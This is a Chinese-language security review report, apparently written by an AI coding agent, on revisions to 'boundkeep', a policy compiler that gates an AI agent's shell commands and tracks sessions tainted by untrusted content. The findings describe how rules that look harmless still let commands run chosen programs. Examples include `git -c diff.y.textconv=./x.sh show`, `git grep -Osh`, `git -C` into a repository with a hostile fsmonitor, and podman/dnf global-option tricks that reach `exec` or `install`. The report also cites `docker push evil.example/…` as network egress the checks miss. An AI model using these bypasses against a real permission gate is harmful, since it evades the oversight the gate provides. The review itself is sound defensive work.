# 规格修订 46、47 的复审

日期：2026-11-29。代码：`52b78b8`（`main`，与 `origin/main` 相同；代码提交是 `00c91f6`，文档 `d1d7ed5`、`52b78b8`）。

审查对象（`git diff b60fec4 00c91f6 -- src`）：
- 修订 46，`compiler/checks.py`：检查 11 的结构核对（`_companions`、`_companion_gap`、`_tool_gap`、`_match_gap`），`_rule_coverage` 里配套规则不算进 `shadowed`、`conflict`、`no-change`，`_once_per_test`、`_more_tests`，`check` 里两处拒绝信息；`compiler/writer.py`：块标量的 `expect`、`merge_text` 的信息、`_now(when)`、`apply(when=)`；`compiler/command.py`：`_note`、`_stamped_now`、`_apply` 取一次时间。
- 修订 47，`compiler/checks.py`：`_runs_code_by_subcommand`、`_probe_line`、`ProgramProbe.look`、`_syntactic` 的新分支；`normalize/programs.py`：`EXEC_SUBCOMMANDS`，`git bisect run`、`podman machine ssh`、`brew bundle|sh|ruby|irb` 的 `exec` 标记；`compiler/canaries.py` 的 7 条金丝雀；提示词版本 3。
- 规格 §8.1 修订 46、47 的部分，`docs/policy-nl.md`，记录 `docs/reports/M4-rev45-review-fixes.md`，新测试 `tests/unit/test_m4_rev45_review_fixes.py`、`tests/unit/test_m4_rev47_subcommands.py`。

**这不是独立复审。** 修订 46、47 是这个会话写的，使用者说"复审修订46、47"。做法和修订 45 的复审一样：
- 请了两个子代理分别找修订 46、修订 47 的错。只给了它们代码、规格、`docs/policy-nl.md` 和新测试，明确不让它们读记录和以前的复审，也没给我自己的判断。
- 我自己同时对照规格读了匹配器与 schema，另写脚本探查。
- 子代理报的每一条，我都用另写的脚本、换了的输入重新量过才写进来；没有重量的都注明"子代理量的"。表里"谁发现"一列写的是谁先量到。

**之后的处理**：使用者说"按建议修"，R47-1、R47-2 用第 5 节的修法 A（改归一化层）。由规格修订 48 处理，记录 `docs/reports/M4-rev46-47-review-fixes.md`；O-5 没有修，写进了已知局限。

**本次改了什么**：
- 新增这份报告。
- 规格和 `CLAUDE.md` 的状态说明里加了指向这份报告的几行。
- 没有改 `src`、规格正文、策略、测试和脚本。

**本次没有做的事**：
- 没有读 `.env`，没有用 LLM 密钥，没有访问真实 LLM 服务，没有读审计日志。
- 没有运行 `boundkeep policy` 或 `boundkeep init`，没有写 `~/.boundkeep`：都是直接调用库函数，用临时的 home。
- 没有读攻击样本和留出批次。
- 没有跑全量、变异。
- 子代理也按这几条做，没有改仓库。一处偏差：修订 47 的子代理有一个脚本先在 Bash 工具里跑了一次，之后在 PowerShell 里重跑，输出相同。

**怎么量的**：
- 三份代码：工作区（`src` 同 `00c91f6`）、修订 45（`b60fec4`，`git archive` 导出到 scratchpad 的 `rev46_47_review\old45\`）、修订 46（提交之前导出的 `old47\`）。每个脚本先打印加载的 `boundkeep.__file__`。
- 判决用 `checks.Judge`（`boundkeep test` 的两台假机器）；"污染会话""被标记的项目"用 `policycli._test_session`，和检查 11 一样。
- 真实程序只用了 Git for Windows 2.48.1，在 scratchpad 里临时建的仓库里跑，命令只写一个标记文件，用完删了。关于 podman、docker、dnf、apt、brew 等"会运行什么"的说法都出自它们的文档，**没有实测**。
- 我的脚本（scratchpad 的 `rev46_47_review\`）：
  - `probe_rule.py` 加 `cases1.json` 到 `cases3.json`：一条 allow 规则检查 5 说什么；约 300 条命令各自的程序、子命令、标记、是否灰色，这条规则单独放不放行，默认策略怎么判。
  - `remeasure_a46.py`、`remeasure_a47.py`、`remeasure_rest.py`：换输入重量子代理的发现，新旧代码各一次（完整的 `checks.check`，再用写入后的文本判）。
  - `real_git_grep.sh`、`real_git_config.sh`：真实 git。
  - `remeasure_old.ps1`：记录里"在旧代码上失败多少条"的两个数。
- 子代理的脚本在 scratchpad 的 `rev46_47_sub\a46\`、`rev46_47_sub\a47\`。

## 1. 结论

**修订 46、47 的代码做到了规格写的，记录里的数字都对得上，没有发现哪里比改之前松。** 但两个修订想堵的那两件事，各自还有路过得去，而且检查的输出会让用户以为已经堵上了：

- **修订 46，中危 1 条（R46-1）**：配套规则的结构核对比的是规则在 Windows 假机器上展开 `~` 之后的样子。allow 写 `~/proj/**`、配套规则把假机器的主目录写死，就被认作配套规则，输出里注明"不可信内容之后不放行"；在任何真实的主目录下，读过不可信内容之后照样由这条 allow 放行。这个洞修订 45 就有，但修订 46 正是为了堵"配套规则比 allow 窄"，而且把原来的两条警告换成了一句保证。
- **修订 47，中危 2 条（R47-1、R47-2）**：修订 47 让提议改成"点名无害的子命令"（拒绝信息、提示词、用法文档都这么说），可点名了无害子命令的 allow 照样能运行命令：
  - `podman`、`dnf`、`apk`、`apt` 等：归一化层不认识的全局选项，它后面的词被当成子命令。放行 `podman ps` 之后，`podman --runroot ps exec web sh -c …` 由规则放行。
  - `git`：`-c` 带归一化层名单之外的配置键、`-C 目录` 指向另一个仓库、`git grep -O程序`，子命令都还是无害的那个。放行 `git show`、`git status`、`git grep` 之后，这三种写法都由规则放行；三种我都用真实的 git 跑过，给的程序确实运行了。
  - 这两条都是归一化层早就有的缺口，新旧代码相同，不是修订 47 引入的；默认策略自己不受影响（它对 git 的放行规则用 `flags_none` 排除了这些选项，对 podman、dnf 没有放行规则）。

另有低危 5 条、信息 6 条，见第 2 节。都没有修。

## 2. 发现

| 编号 | 级别 | 谁发现 | 什么时候有的 | 一句话 |
|---|---|---|---|---|
| R46-1 | 中 | 子代理 | 修订 45，修订 46 没有堵上并给了保证 | 配套规则的 `path_glob` 写死假机器的主目录时被认作配套规则，真实主目录下不可信内容之后照样放行 |
| R47-1 | 中 | 子代理 | 归一化层（M1 起），修订 47 的建议正好踩上 | 不认识的全局选项把后面的词当子命令：点名 `podman ps` 的 allow 放行 `podman --runroot ps exec …` |
| R47-2 | 中 | 两边 | 归一化层（M1 起），同上 | 点名无害子命令的 git allow：`-c` 名单外的键、`-C 目录`、`git grep -O程序` 运行给定的程序 |
| R47-3 | 低 | 两边 | 修订 47（表的范围） | 表里漏了自己条目的近亲：`podman unshare`、`dnf in`、`dnf localinstall`、`apt satisfy`、`brew test` 等 |
| R46-2 | 低 | 子代理 | 修订 46 | 第二道（再判）拒绝时，"不可信内容之后不放行"那行注明还留着 |
| R46-3 | 低 | 子代理 | 修订 46 | 和 allow 一样宽的配套规则被拒绝，其中一种的拒绝信息说它"更窄" |
| R46-4 | 低 | 子代理 | 修订 46 | 配套规则在它命中的测试上全被别的规则盖住时，原有的 `shadowed` 警告没了 |
| R47-4 | 低 | 子代理 | 修订 47 | `brew bundle` 的任何写法（`list`、`check`、`dump`）现在都算联网、写、运行代码，还成了污染来源 |
| O-4 | 低 | 两边 | 修订 44（M4），范围之外 | 检查 7（联网）也只问程序名本身：放行 `git fetch`、`docker push`、整个 `gh` 不因为没写 `domain_in` 被拒绝 |
| O-5 | 低 | 子代理 | 修订 44（M4），范围之外 | 没有子命令的程序靠选项运行命令（`split --filter=`、`man -P`、`zip -TT`），检查 5 没有结论 |
| R46-5 | 信息 | 子代理 | 修订 46 | `test-expect` 每条测试列一次之后，落在第 5 行的测试另一台假机器那一行既不显示也不计数 |
| R46-6 | 信息 | 子代理 | 修订 46 | 文件末尾的块标量 `expect` 旧代码能改写对，现在一律拒绝（符合规格） |
| R47-5 | 信息 | 子代理 | 修订 47 | 只放行版本探测（没有子命令）的 allow 被拒绝，信息建议"列出子命令"，照做也匹配不上 |
| R47-6 | 信息 | 子代理 | 修订 47 | 表的 28 个程序里只有 11 个真由表决定；新的属性测试拿归一化层自己的标记当标准；金丝雀眼下抓不到检查 5 漏掉的 |
| R47-7 | 信息 | 子代理 | 修订 47 | `docker network create`、`docker volume create` 的子命令也是 `create`，一起被拒绝；已知局限没有提 |
| R47-8 | 信息 | 两边 | 修订 46、47 的文档 | 规格、用法文档、提示词里几处与代码不一致 |

### R46-1（中）：配套规则的 `path_glob` 是展开之后才比的

`_companions` 比较的是 `candidate.policies["windows"].rules`，其中 `path_glob` 的 `~` 在加载时已经按 Windows 假机器的主目录展开。所以写死那个主目录的 glob 和 allow 的 `~` glob 在核对时"相同"，换一个主目录就不同了。假机器的主目录印在提议用的提示词里，提议者看得到。

我量的（`remeasure_a46.py`，默认策略与小策略结果相同）：

- **提议**：allow `tool: [Bash]`、`program: mvn`、`path_glob: ["~/proj/**"]`、`path_inside_project: true`；两条 ask 规则的 `path_glob` 写 `c:/users/testuser/proj/**`，各带一个会话条件；测试都写 `platform: [windows]`。
- **新代码**：不拒绝，写入，注明"rule … does not allow after untrusted content: … in a session that read untrusted content, … in a project a session that read untrusted content wrote to"。
- **写入之后**，`mvn -f app/pom.xml test` 在读过不可信内容的会话、被标记的项目里：

  | 机器与主目录 | 判决 |
  |---|---|
  | Windows，`C:\Users\testuser`（假机器） | ask |
  | Windows，`C:\Users\dana` | allow，由这条 allow |
  | POSIX，`/home/testuser`、`/home/dana` | allow，由这条 allow |

- **更隐蔽的一种**（我加的）：allow 写三条 glob（`~/proj/**` 和两台假机器的主目录各一条），配套规则写后两条，测试不限平台。两台假机器上都是 ask，第二道也通过；主目录是 `dana` 时两个平台都是 allow。所以改成"两台假机器都比"修不了，得比展开之前的原文。
- **对照**：配套规则也写 `~/proj/**` 时，四种主目录下都是 ask。
- **旧代码（修订 45）**：同样的提议同样写入、同样放行，但输出是 `shadowed`、`conflict` 两条警告；新代码是一句保证。
- 子代理另量了 13.2 万组随机的 allow 与配套规则（所有 shell 动作碰得到的字段，两个工具，两台假机器，真实匹配器）：被认作配套规则、而 allow 放行得了某个动作的有 5718 组，反例 14 个，全是这一类。这个数我没有重跑；我自己对着匹配器逐个字段看过，没有找到别的绕法（与规则动作有关的分支都只让 ask / deny 多匹配）。

评为中危：它破的正是检查 11 要防的事，在所有真实的机器上都成立，输出还带着一句保证；但要提议者故意或照抄假机器的路径这么写，用户又没有对这条奇怪的路径起疑，所以不是高危。规格里"这样的规则在这个情形下总比 allow 严""配套规则的核对没有错时，它（再判）总会通过"两句，对带 `~` 的 glob 不成立。

### R47-1（中）：不认识的全局选项，后面的词被当成子命令

`_h_docker` 和包管理器的处理按各自的选项表扫描；表里没有的长选项被当成不带值的开关，于是它的值成了"子命令"。只有 `_h_git` 把不认识的全局选项判成灰色。

我量的（`remeasure_a47.py`，完整的检查，默认策略与小策略；新旧代码逐行相同）：

| 提议的 allow（都不拒绝、没有警告、写入） | 之后由这条规则放行的（新会话与污染会话，两台假机器） |
|---|---|
| `podman`，子命令 `ps`、`images`、`version` | `podman --runroot ps exec web sh -c 'touch /w/x'`、`podman --connection version run --rm alpine sh -c id`、`podman --out images unshare ./scripts/x.sh`、`podman --identity ps machine ssh vm ./x.sh` |
| `dnf`，子命令 `list`、`info`、`repolist` | `dnf -y --releasever list install ./x.rpm`、`dnf --enablerepo repolist install x` |
| `docker`，子命令 `ps`、`images`、`version` | `docker buildx --builder images build .` |

- 对照：`podman exec web …`（不绕）仍是灰色；`podman --log-level ps exec …`（选项在表里）仍是灰色；`docker --tlscacert ps exec app id` 仍是灰色。
- 没有这些提议时，默认策略对上面的命令都是灰色（问）。
- 子代理还量到 `apk --cache-dir list add x`、`apt -a list install x`、`yum --disablerepo list install x`，以及 PowerShell 里同样的结果；我没有重量这几条。
- 这些选项按各自的文档确实带一个值（`podman --runroot`、`--connection`、`--out`、`--identity`，`dnf --releasever`、`--enablerepo`），所以真实程序执行的是后面的 `exec`、`install`。没有实测。`dnf`、`apk`、`apt` 的安装要 root，而带 `sudo` 的命令 allow 从不匹配，所以它们只在已经是 root 的环境（容器里）成立；`podman` 不需要 root。
- 金丝雀一条也没有触发（提议都写入了）。

评为中危：检查给的是"0 条拒绝、0 条警告"，而这种写法正是修订 47 的拒绝信息、提示词和用法文档建议的；够得着的正是金丝雀点名的 `podman exec`、`podman machine ssh`，外加直接在主机上运行命令的 `podman unshare`。不是修订 47 引入的。

### R47-2（中）：点名无害子命令的 git allow

三种写法，子命令都还是提议点名的那个，动作不是灰色、不带 `exec`（`remeasure_a47.py`；新旧代码相同）：

- **`-c` 带名单之外的键**：放行 `git` 的 `describe`、`shortlog`、`show`、`status` 之后，`git -c diff.y.textconv=./x.sh show HEAD`、`git -c gpg.x509.program=./x.sh show --show-signature HEAD` 由规则放行。名单里的键（`core.pager`）仍是灰色。子代理量到的键更多：`diff.<名>.command`、`filter.<名>.clean`、`gpg.openpgp.program`、`gpg.ssh.defaultKeyCommand`、`trailer.<名>.cmd`、`browser.<名>.cmd`、`tar.<名>.command`、`remote.<名>.uploadpack` 与 `receivepack`，并用真实 git 逐个确认运行了（`man.<名>.cmd` 在 Windows 上没有运行）；这几个我没有重跑。
- **`-C 目录`、`--git-dir`**：同一条规则放行 `git -C ./vendor/lib status`、`git --git-dir=./other.git --work-tree=. status`。那个仓库自己的配置可以点名程序。
- **`git grep -O程序`**：放行 `git grep` 之后，`git grep -Osh TODO`、`git grep -O./x.sh TODO`、`git grep --open-files-in-p=./x.sh TODO`（长选项的缩写）由规则放行；只有完整写法 `--open-files-in-pager=` 是灰色。

真实 git（2.48.1，`real_git_grep.sh`、`real_git_config.sh`，临时仓库）：

| 命令 | 结果 |
|---|---|
| `git grep -Osh 关键词`（仓库里有一个含关键词的脚本） | 运行了那个脚本 |
| `git -c diff.y.textconv=./x.sh show HEAD`、`… log -p -1`（`.gitattributes` 里写 `*.txt diff=y`） | 运行了 `x.sh` |
| `git -C ./vendor/lib status`（那个仓库的配置里 `core.fsmonitor` 指向一个程序） | 运行了那个程序 |
| 对照：`git show HEAD`、外层仓库的 `git status` | 没有运行 |

- 第一、二种只需要仓库里的文件（一个脚本、一行 `.gitattributes`）；第三种需要项目里有另一个带 `.git` 的目录，比如解包出来的。
- 默认策略自己的 `allow-git-read-only` 用 `flags_none` 排除了 `-c`、`-C`、`--git-dir`、`--work-tree`、`--exec-path` 等，没有放行 `git grep`，所以默认策略单独对上面每一条都是灰色。检查 5 对提议的 git allow 既不要求、也不提示这些。
- `git grep -O` 这条两边各自量到；`-c`、`-C` 是子代理先量到的。

评为中危：git 是提议最可能点名的程序；提议得到"0 条拒绝、0 条警告"；之后不可信内容只要能往仓库里放文件，就能借它运行。不是修订 47 引入的，但修订 47 的建议（"改成点名无害的子命令，如 `git status`"）没有说这样的规则还需要 `flags_none`。

### R47-3（低）：表里漏了自己条目的近亲

规格说了表是有限的名单，举的例子是 `gh extension`、`gh alias set --shell`、`brew services`。量下来漏的还有紧挨着表里条目的（`probe_rule.py`；点名它们的 allow 检查 5 没有结论，命令不是灰色、不带 `exec`，默认策略是灰色）：

- `podman`：`unshare`（`podman unshare ./x.sh` 直接在主机上运行命令）、`kube play` 与 `play kube`、`pod start`、`healthcheck run`、`restart`（`start` 在表里）。
- `dnf` / `yum`：`in`（就是 `install`）、`up`、`localinstall`、`shell`、`builddep`、`swap`、`module install`、`group install`、`history redo`。
- `apt` / `apt-get`：`satisfy`、`dselect-upgrade`、`build-dep`。
- `brew`：`test`、`postinstall`、`prof install`、`debugger install`、`alias`，以及任何不认识的子命令（外部命令 `brew-<名>`）。
- `docker`：`stack deploy`、`service update --args`、`plugin install`。

评为低危：要提议明确点名这些子命令。其中 `podman unshare` 和修订 47 补上的 `podman machine ssh` 是同一类。表和归一化层是一致的（子代理核对了表里 232 项在三种环境下都带 `exec`），缺的是归一化层的名单。

### R46-2（低）：第二道拒绝时注明还在

R46-1 的提议去掉测试的平台限制之后，再判在 POSIX 假机器上查出来并拒绝，但 `_companions` 先加的那行注明没有撤：输出里同时有"does not allow after untrusted content"和"allows …, also in a session that read untrusted content … although rule … should take over there"，拒绝信息还建议加一条提议里已经有的规则（`remeasure_a46.py`）。反正是拒绝，所以低危。

### R46-3（低）：一样宽的配套规则被拒绝

`remeasure_a46.py`，放行 `cargo test`，小策略：

- allow 不写 `platform`，配套规则写 `platform: [windows, posix]`：拒绝，信息说"its platform is narrower than the allow's (which has none)"。它并不更窄：假如写入，两台假机器、两种情形下都是 ask。
- allow 写 `tool: [Bash, PowerShell]`，每个工具每种情形各一条配套规则：拒绝（"its tool does not take PowerShell"）。合起来其实盖住了。
- 子代理还量到：allow 点名 `[pytest, npm]`、自带的配套规则只管 `npm`、`pytest` 由默认策略的规则管，也被拒绝；直接调用 `_companion_gap` 时，`flags_any` 的超集、`flags_none` 的子集、不写 `access` 的更宽写法都被拒绝。

除了第一条的措辞，这些都符合规格的写法（一条规则、集合相等），记录第 3 节也说了"结构核对是保守的"。`docs/policy-nl.md` 写的是"`tool`、`platform` 至少和 allow 一样宽"，与第一条不符。

### R46-4（低）：配套规则被别的规则全盖住时不再警告

`remeasure_rest.py`：小策略里已有一条拒绝 `wget` 的规则；提议放行 `cargo`，两条 ask 规则点名 `[wget, cargo]`，它们命中的测试全是 `wget`（都被那条 deny 盖住）。

- 旧代码：两条 `shadowed`（"is overruled on every test it matches by deny-wget: it changes no verdict there"）。
- 新代码：没有这两条，只有 `allow-repo-code` 和那行注明。

`cargo` 在两种情形下确实是 ask，注明没错；丢的是"这两条规则在它们自己的测试上不改变任何判决"这个信息。没有找到用配套规则的身份藏住 allow 自己的警告、或者别的两条新规则之间的 `conflict` 的办法（子代理量的）。

### R47-4（低）：`brew bundle` 的副作用

`remeasure_rest.py`，新旧代码对照：

| 命令 | 旧 | 新 |
|---|---|---|
| `brew bundle list`、`check`、`dump --file=-`、`brew bundle` | 没有标记，不是污染来源 | `exec`、`file_write`、`network_egress`；`sources.network_source` 是 `brew`（算读了远端内容） |
| `brew install wget` | `exec`、`file_write`、`network_egress`，不是污染来源 | 同左 |

- 也就是：只读的 `brew bundle list` 现在在默认策略下要问，并且让会话被当成读过不可信内容；而 `brew install` 不算。原因是 `session/sources.py` 的 `_MOVES_CODE["brew"]` 里有 `install` 等，没有 `bundle`。
- 子代理比了 318 行命令（三种环境）：变了的 89 行都是 `brew bundle`、`brew sh|ruby|irb`、`podman machine ssh`、`git bisect run`，都是变严；其余 229 行相同。这个数我没有重跑。
- 规格写了 `brew bundle` 带联网与写，没写它成了污染来源，也没写只读的几种写法一并受影响。只量了纯函数，没有量守护进程实际记了什么。

### O-4（低，范围之外）：联网检查也只问程序名本身

检查 7 的"它的程序经归一化层判为联网"问的是只有程序名的一行，和修订 47 之前的检查 5 一样。所以（`probe_rule.py` 的 `cases3.json`，`_syntactic` 没有任何结论）：放行 `git push`、`git fetch`、`gh pr`、`docker pull|push|login`、`brew update|tap|fetch`、`apt update|download|source`，或者整个 `gh`，都不因为没写 `domain_in` 被拒绝。

- 默认策略上不变松：它自己的联网规则（`net-unknown-destination` 等）照旧问，最严者胜。
- 没有那些规则的策略上，这些命令由新规则放行。子代理在小策略上用完整的检查量到 `docker push evil.example/…`、`git fetch https://…` 写入并放行；`git push` 被已有的金丝雀拒绝。
- 修订 47 的"程序 子命令"那一行其实已经拿到了联网标记，只是没有用。

### O-5（低，范围之外）：靠选项运行命令的程序

`remeasure_a47.py`：放行 `split`、`man`、`zip`、`diff3`（不写子命令）的提议在两种策略上都写入，没有任何结论；之后 `split --filter=./x.sh a.txt`、`man -P ./x.sh ls`、`zip -T -TT ./x.sh a.zip f`、`diff3 --diff-program=./x.sh a b c` 由规则放行（默认策略单独是灰色）。新旧代码相同。这些选项是否真的运行给定的程序，出自文档，没有实测。

子代理另量到（我没有重量）：`less +'!命令'`、`sdiff --diff-program=`；带 `domain_in` 的 `ssh` allow 在小策略上放行 `ssh 主机 ./x.sh`；`docker --config ./d compose ps`、`DOCKER_CONFIG=./d docker compose ps`、`apt -o Dir::Bin::dpkg=./x.sh list` 由点名 `ps`、`list` 的规则放行（其中 `docker --config` 和环境变量前缀两条我重量了，确实放行；它们会不会让真实程序运行那个目录里的东西没有量）。

列在这里是因为修订 47 的前提（"只问程序名本身查不出来"）对选项同样成立。

### 信息

- **R46-5**：`_once_per_test` 之后，一条测试两台假机器判决不同会占两行。它落在第 5 行时，第二行被截掉，`_more_tests` 又因为这条测试"已经显示过"不计数（`remeasure_a46.py`：7 行里显示 5 行，"and 1 more such tests"，第 5 条测试 POSIX 那一行两头都不在）。
- **R46-6**（子代理量的）：`expect: |-` 在文件最后时，旧代码改写得对，新代码按测试拒绝。符合规格。子代理试了 14 种 `expect` 的写法，能加载的要么改写正确、要么按测试拒绝；没能触发 `merge_text` 里新加的那条信息。
- **R47-5**：只放行版本探测的 allow（`flags_any: [--version]`，没有子命令）被拒绝，信息建议"list the subcommands it may run in subcommand"，可带 `subcommand` 的规则匹配不上没有子命令的命令。拒绝本身是对的：我在旧代码上量到，这样的规则（加上 `flags_none: [--version-with-arguments]` 也一样）写入之后放行 `podman exec app sh --version`、`podman --version exec app sh`。所以修订 47 在这里其实堵了一个洞，只是信息给的做法行不通。默认策略已经放行 `docker --version`。
- **R47-6**（子代理量的）：
  - 表里 28 个程序，只有 11 个由表决定（`apk`、`apt`、`apt-get`、`aptitude`、`brew`、`dnf`、`microdnf`、`yum`、`docker`、`git`、`podman`）。其余要么在 `allow-repo-code` 名单里，要么程序名本身就带 `exec`（`gem`、`conda`、`mamba`、`pipenv` 等），在到表之前已经被"归一化层判为运行代码"拒绝，连 `gem list`、`conda list` 也是。规格却把 `gem`、`conda` 列在表管的包管理器里；"已知偏严"只提了 `ruff`、`black`、`isort`。
  - `test_every_subcommand_in_the_table_runs_code_for_the_normalizer` 对这些程序名本身带 `exec` 的程序是空转的。
  - 新的属性测试（检查 5 放过的 allow 放行的命令都不带 `exec`）拿归一化层自己的标记当标准，所以看不到 R47-1、R47-2。
  - 7 条金丝雀的程序和子命令都在表里，能放行它们的规则先被检查 5 拒绝，所以眼下抓不到检查 5 漏掉的东西，是防表退化的网。
  - 子代理的扫描：34 个程序乘 369 个首词乘 16 个次词，共 200736 行；带 `exec` 且不是灰色的 101517 行，按它们的程序和子命令写 allow，全部被拒绝或得到 `allow-repo-code`。这个扫描丢掉了归一化成多个动作的行，没有报丢了多少。
- **R47-7**（子代理量的）：`docker network create`、`docker volume create`、`docker context create`、`docker buildx create` 的子命令都是 `create`，带 `exec`，所以点名 `create` 的 allow 整个被拒绝。已知局限只提了 `git bisect`、`podman machine`。
- **R47-8**，文档与代码不一致的地方：
  - 规格 §8.1 的标题只写到修订 46。
  - 规格检查 5 说包管理器"`gem`、`conda` 等"由表管（见 R47-6）。
  - 规格检查 11 的两句话对带 `~` 的 glob 不成立（见 R46-1）；没有写核对是在 Windows 假机器展开之后做的。
  - 规格说拒绝时指出"最接近的那条"，代码取的是第一条与 allow 有共同程序的新规则。
  - `docs/policy-nl.md`：`allow-after-untrusted` 一行说"至少和 allow 一样宽"（见 R46-3），没有 `path_glob` 三个限定词的要求；"放行 `pytest`、`mypy` 等不必另加"只在 allow 的 `tool` 不超出 `[Bash, PowerShell]` 时成立（子代理量的）。
  - 提示词、拒绝信息、用法文档都建议"点名无害的子命令"，都没有说 R47-1、R47-2。
  - `_probe_line` 在 PowerShell 里用单引号包住子命令，但 PowerShell 把 U+2018、U+2019 也当单引号，含这两个字符的子命令问的不是它声称的那一行。子代理没有找到能借此让规则通过的写法（表先查，规则的子命令又必须和动作的相同）。

## 3. 核对过、没有问题的

- **记录里的数字**（`remeasure_old.ps1`，先核对加载的是哪棵树）：修订 46 的新测试在修订 45 的代码上 36 条全部失败；修订 47 的新测试在修订 46 的代码上 69 条失败、22 条通过，修订 46 的测试在那棵树上 36 条通过。全量（31134 passed、169 skipped，合计 31303）是这个会话在 `d1d7ed5` 上跑的，没有重跑。
- **修订 46 的结构核对，`~` 以外**：`tool`、`platform`、`match` 每个字段的比较方向都对；会话条件是只能写 `true` 的字段；`access`、`except_*` 没有 `path_glob` 时 schema 不收；匹配器里与规则动作有关的分支（路径键过长、`project_trusted` 不明、内部错误）都只让 ask / deny 多匹配。Bash 只配 Bash 而 allow 也管 PowerShell、allow 整个 `npm` 而配套只管 `test`，都拒绝（子代理端到端量了 180 种命令、机器、会话的组合，不可信内容之后 0 条放行）。
- **修订 46 的写入**：注释、历史记录、备份文件名用同一个时间（子代理给了一个固定的时间，三处一致）；没有别处再取时间。
- **修订 47 说到的情形**：放行 `docker exec`、整个 `docker`、`git difftool`、`git bisect`、整个 `brew`、`podman` 的提议，旧代码写入、新代码按 `allow-runs-code` 拒绝。
- **`docker` 的分组**：`docker compose exec …`、`docker container run …`、`docker buildx bake` 的子命令是 `exec`、`run`、`bake`，不是组名；所以点名 `compose`、`container` 的 allow 放行不了它们。`docker` 自己的全局选项（`--context`、`-H`、`--config`、`--tlscacert`）不会把后面的词变成子命令。
- **git 的其余写法**（`probe_rule.py`）：不认识的全局选项、不认识的子命令（`hook`、`shell`、`for-each-repo`、别名）、`submodule foreach`、`rebase -x`（分开或紧贴）、`clone -u`、`--upload-pack`、`--receive-pack`、`--ext-diff`、名单里的 `-c` 键、`--exec-path` 都是灰色，allow 匹配不上。
- **程序名的写法**（子代理量的）：`docker.exe`、`/usr/bin/docker`、引号拆开的写法解析成同一个程序；`./docker`、`PATH=.:$PATH …`、`GIT_DIR=`、`cmd /c docker exec` 是灰色。
- **解析器没有就绪时**：表照样拒绝只管 PowerShell 的 `docker exec`、整个 `docker`。
- 仓库没有改动：`git status --short` 是空的，HEAD 是 `52b78b8`。

## 4. 建议

按顺序，都先改规格：

1. **R46-1（连同 R46-2）**：配套规则的 `path_glob`（以及其它在加载时会展开的值）按展开之前的原文比较；或者用第三个、不出现在任何文档里的主目录再加载一次，三份都相同才算。第二道拒绝时撤掉那行注明。
2. **R47-1、R47-2（要使用者先定设计，见第 5 节）**：两处都是"归一化层没有把这条命令判成灰色或运行代码"，修在归一化层最干净，但归一化层一动要重跑语料、金样和评测；只在检查 5 里修则挡不住用户手写的规则。
3. **R47-3**：把近亲补进归一化层的名单（`podman unshare`、`kube`、`play`、`pod`、`healthcheck`、`restart`；`dnf` / `yum` 的别名与 `localinstall`、`shell`、`builddep`、`swap`、`module`、`group`、`history`；`apt satisfy`、`dselect-upgrade`、`build-dep`；`brew test`、`postinstall`、`prof`、`debugger`、`alias`、`services`）。表会跟着变。
4. **O-4**：检查 7 也看"程序 子命令"那一行的联网标记。
5. **R47-4**：`brew bundle` 进 `_MOVES_CODE`（和 `brew install` 一样算搬运代码，不算读远端内容），或者在规格里写明。
6. **R46-3、R46-4、R46-5、R47-5、R47-7、R47-8**：改文字或小改：`platform` 两个都列出时算作不限；`shadowed` 对配套规则只在"被自己的 allow 之外的规则全盖住"时保留；第 5 行截断时把同一条测试的另一行带上；版本探测那条拒绝信息换个说法；已知局限补上 `create` 的同名和 `gem`、`conda`。
7. **O-5**：范围之外，量大。建议另列一项，先决定检查 5 对"没有子命令、但有运行命令的选项"的程序要不要管。

## 5. R47-1、R47-2 要定的设计

| 修法 | 做什么 | 挡得住 | 挡不住、代价 |
|---|---|---|---|
| A. 归一化层（推荐） | `docker`、`podman`、包管理器：子命令之前不认识的选项判灰色，和 `git` 现在一样。`git`：`-c` 的键按模式判（`diff.*.textconv`、`diff.*.command`、`filter.*.*`、`gpg.*.program`、`trailer.*.cmd` 等，或者干脆除一份只读名单之外都判灰色）；`-C`、`--git-dir`、`--work-tree` 指向别处时判灰色；`git grep -O…` 和长选项的缩写按前缀认 | 提议的规则和用户手写的规则都挡住，因为灰色的动作 allow 从不匹配 | 归一化层的判决会变（多出一些灰色），要重跑语料、金样、评测和全量；默认策略的 `allow-git-read-only` 已经排除了这些选项，预计它的判决不变，但要量 |
| B. 只改检查 5 | 提议的 git allow 必须带和 `allow-git-read-only` 一样的 `flags_none`，否则拒绝；`podman`、`dnf` 等的 allow 加一条金丝雀式的再判（把"不认识的选项 加 点名的子命令 加 `exec …`"拼出来判一次） | 经过 `boundkeep policy` 的提议 | 用户手写的规则照旧；拼出来的写法是有限的；`flags_none` 按完整的选项名比较，缩写（`--git-d=`）要另外处理 |
| C. 只写进文档 | 已知局限里写明，提示词里告诉提议者给 git 的 allow 加 `flags_none` | 什么也挡不住，只是不再给人"已经安全"的印象 | 中危留着 |

推荐 A：两条的根子都在归一化层，B 只是在检查里再抄一遍归一化层该知道的事，而且抄不全。A 做完之后，新的属性测试（R47-6）应该换一个不依赖归一化层标记的标准，比如拿这份报告里的命令当固定的反例。
